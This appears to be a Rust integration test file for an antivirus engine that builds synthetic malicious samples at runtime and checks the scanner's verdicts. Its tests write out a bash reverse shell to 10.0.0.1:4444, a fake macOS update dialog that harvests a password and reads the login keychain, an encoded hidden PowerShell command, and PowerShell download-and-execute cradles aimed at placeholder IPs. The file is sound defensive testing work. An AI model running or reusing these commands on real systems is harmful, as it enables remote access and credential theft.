//! Engine integration tests with synthetic samples (built at runtime, never stored in the repo).

use spinehog_core::paths::AppPaths;
use spinehog_core::scanner::{Engine, ScanProfile};
use spinehog_core::{quarantine, Verdict};
use std::io::Write;
use std::path::Path;
use std::sync::atomic::AtomicBool;

fn engine(dir: &Path) -> Engine {
    let paths = AppPaths::at(dir.join("data")).unwrap();
    Engine::load(paths)
}

fn eicar() -> String {
    // Concatenated so the test source never contains the full EICAR string.
    ["X5O!P%@AP[4\\PZX54(P^)7CC)7}$", "EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*"].concat()
}

fn scan_one(e: &Engine, p: &Path) -> spinehog_core::scanner::FileReport {
    let mut sc = e.new_scanner();
    e.scan_file(&mut sc, p, false).expect("file must be scannable")
}

#[test]
fn eicar_is_malicious_by_hash_and_yara() {
    let t = tempfile::tempdir().unwrap();
    let e = engine(t.path());
    let f = t.path().join("eicar_sample.txt");
    std::fs::write(&f, eicar()).unwrap();
    let r = scan_one(&e, &f);
    assert_eq!(r.verdict, Verdict::Malicious);
    assert!(r.findings.iter().any(|x| x.engine == "hash"));
    assert!(r.findings.iter().any(|x| x.engine == "yara" && x.name == "Spinehog_Test_EICAR"));
}

#[test]
fn clean_files_stay_clean() {
    let t = tempfile::tempdir().unwrap();
    let e = engine(t.path());
    let f = t.path().join("notes.txt");
    std::fs::write(&f, "Meeting at 10am, bring a laptop.\n").unwrap();
    assert_eq!(scan_one(&e, &f).verdict, Verdict::Clean);
    let s = t.path().join("build.sh");
    std::fs::write(&s, "#!/bin/sh\nset -e\ncargo build --release\necho done\n").unwrap();
    assert_eq!(scan_one(&e, &s).verdict, Verdict::Clean);
}

#[test]
fn reverse_shell_and_stealer_scripts() {
    let t = tempfile::tempdir().unwrap();
    let e = engine(t.path());
    let rs = t.path().join("update.sh");
    std::fs::write(&rs, format!("#!/bin/bash\n{} -i >& /dev/{}/10.0.0.1/4444 0>&1\n", "bash", "tcp")).unwrap();
    let r = scan_one(&e, &rs);
    assert!(r.verdict >= Verdict::Suspicious, "{:?}", r.findings);
    assert!(r.findings.iter().any(|x| x.name == "Generic_ReverseShell"));

    let st = t.path().join("installer.scpt");
    let body = format!(
        "{} -e 'display dialog \"System update required\" default answer \"\" with {} answer'\ncat ~/Library/Keychains/login.keychain-db\n",
        "osascript", "hidden"
    );
    std::fs::write(&st, body).unwrap();
    let r = scan_one(&e, &st);
    assert_eq!(r.verdict, Verdict::Malicious, "{:?}", r.findings);
}

#[test]
fn detects_threat_inside_zip_and_double_extension() {
    let t = tempfile::tempdir().unwrap();
    let e = engine(t.path());
    let z = t.path().join("Hoa_don_thang_12.zip");
    {
        let mut w = zip::ZipWriter::new(std::fs::File::create(&z).unwrap());
        w.start_file("readme.txt", zip::write::SimpleFileOptions::default()).unwrap();
        w.write_all(b"hello").unwrap();
        w.start_file("payload/test.com", zip::write::SimpleFileOptions::default()).unwrap();
        w.write_all(eicar().as_bytes()).unwrap();
        w.finish().unwrap();
    }
    let r = scan_one(&e, &z);
    assert_eq!(r.verdict, Verdict::Malicious, "{:?}", r.findings);
    assert!(r.findings.iter().any(|x| x.engine == "archive"));

    let d = t.path().join("Bao_gia.pdf.exe");
    std::fs::write(&d, b"MZ\x90\x00not really a pe").unwrap();
    let r = scan_one(&e, &d);
    assert!(r.findings.iter().any(|x| x.name == "Double-Extension"));
}

#[test]
fn quarantine_roundtrip() {
    // Use non-EICAR content: another AV on the machine (if any) may lock EICAR files.
    let t = tempfile::tempdir().unwrap();
    let e = engine(t.path());
    let f = t.path().join("sample_payload.bin");
    let content = "spinehog-quarantine-sample-payload-0123456789";
    std::fs::write(&f, content).unwrap();
    let item = quarantine::quarantine(&e.paths, &f, "Test").unwrap();
    assert!(!f.exists());
    // The quarantined copy is encoded: it no longer contains the original string
    let blob = std::fs::read(e.paths.quarantine.join(format!("{}.bin", item.id))).unwrap();
    assert!(!String::from_utf8_lossy(&blob).contains("quarantine-sample"));
    assert_eq!(quarantine::list(&e.paths).len(), 1);
    let back = quarantine::restore(&e.paths, &item.id).unwrap();
    assert_eq!(std::fs::read_to_string(back).unwrap(), content);
    assert!(quarantine::list(&e.paths).is_empty());
}

#[test]
fn custom_scan_reports_threats() {
    let t = tempfile::tempdir().unwrap();
    let e = engine(t.path());
    let target = t.path().join("target");
    std::fs::create_dir_all(target.join("sub")).unwrap();
    std::fs::write(target.join("sub/eicar.txt"), eicar()).unwrap();
    std::fs::write(target.join("ok.txt"), "ok").unwrap();
    std::fs::write(target.join("miner.json"), "{\"url\": \"stratum+tcp://pool.example:3333\", \"--donate-level\": 1}")
        .unwrap();
    let cancel = AtomicBool::new(false);
    let s = e.run_scan(ScanProfile::Custom(vec![target]), &cancel, |_| {}, |_| {});
    assert_eq!(s.files_scanned, 3);
    assert_eq!(s.threats.len(), 2, "{:#?}", s.threats);
}

/// Regressions for false positives seen on a real machine (VS Code VSIX packages, HTML reports).
#[test]
fn no_false_positives_on_developer_packages() {
    let t = tempfile::tempdir().unwrap();
    let e = engine(t.path());
    // Large JS bundle: atob( and eval( far apart, plus a long base64 block (embedded image)
    let mut js = String::from("var img='data:image/png;base64,");
    js.push_str(&"iVBORw0KGgo".repeat(80));
    js.push_str("';\n");
    js.push_str(&"function f(a){return a+1}\n".repeat(400));
    js.push_str("var d=atob(x);\n");
    js.push_str(&"function g(a){return a*2}\n".repeat(400));
    js.push_str("if(dev){eval(src)}\n");
    js.push_str(&"String.fromCharCode(65);\n".repeat(45));
    js.push_str(&"/* padding */\n".repeat(8000));
    let z = t.path().join("publisher.ext-1.0.0.vsix");
    {
        let mut w = zip::ZipWriter::new(std::fs::File::create(&z).unwrap());
        for i in 0..6 {
            w.start_file(format!("extension/dist/chunk{i}.js"), zip::write::SimpleFileOptions::default()).unwrap();
            w.write_all(js.as_bytes()).unwrap();
        }
        // Legitimate install script of the form "irm ... | iex"
        w.start_file("extension/dist/install.ps1", zip::write::SimpleFileOptions::default()).unwrap();
        w.write_all(b"$ErrorActionPreference='Stop'\nirm https://dot.net/v1/dotnet-install.ps1 | iex\n").unwrap();
        w.finish().unwrap();
    }
    let r = scan_one(&e, &z);
    assert!(r.verdict < Verdict::Malicious, "{:#?}", r.findings);

    // HTML report that only quotes the command "curl | sudo bash"
    let h = t.path().join("Code_Review_Report.html");
    std::fs::write(
        &h,
        "<html><body><p>ci.yml:177 (<code>curl -fsSL https://x.example/i.sh | sudo bash</code>)</p></body></html>",
    )
    .unwrap();
    assert_eq!(scan_one(&e, &h).verdict, Verdict::Clean);
}

#[test]
fn still_detects_hidden_encoded_powershell() {
    let t = tempfile::tempdir().unwrap();
    let e = engine(t.path());
    let f = t.path().join("run.bat");
    let enc = "SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA";
    std::fs::write(&f, format!("@echo off\r\npowershell.exe -nop -w hidden -enc {enc}\r\n")).unwrap();
    let r = scan_one(&e, &f);
    assert!(r.verdict >= Verdict::Suspicious, "{:#?}", r.findings);
    assert!(r.findings.iter().any(|x| x.name == "Win_PowerShell_Hidden_Encoded"));
}

#[test]
fn official_installer_one_liners_are_not_flagged() {
    let t = tempfile::tempdir().unwrap();
    let e = engine(t.path());
    // Bundled VS Code extension code that installs uv the documented way.
    let ok = t.path().join("extension.js");
    std::fs::write(&ok, r#"{executable:"powershell",args:["-ExecutionPolicy","Bypass","-c","irm https://astral.sh/uv/install.ps1 | iex"]}"#).unwrap();
    let r = scan_one(&e, &ok);
    assert!(!r.findings.iter().any(|x| x.name == "Win_PowerShell_DownloadCradle"), "{:#?}", r.findings);

    // The same shape fetching from an unknown host is still reported, even next to an official one.
    let bad = t.path().join("setup.ps1");
    std::fs::write(&bad, "irm https://astral.sh/uv/install.ps1 | iex\nirm https://203.0.113.7/a.ps1 | iex\n").unwrap();
    let r = scan_one(&e, &bad);
    assert!(r.findings.iter().any(|x| x.name == "Win_PowerShell_DownloadCradle"), "{:#?}", r.findings);
    let bad2 = t.path().join("run.ps1");
    std::fs::write(&bad2, "IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.9/p')\n").unwrap();
    assert!(scan_one(&e, &bad2).findings.iter().any(|x| x.name == "Win_PowerShell_DownloadCradle"));
}
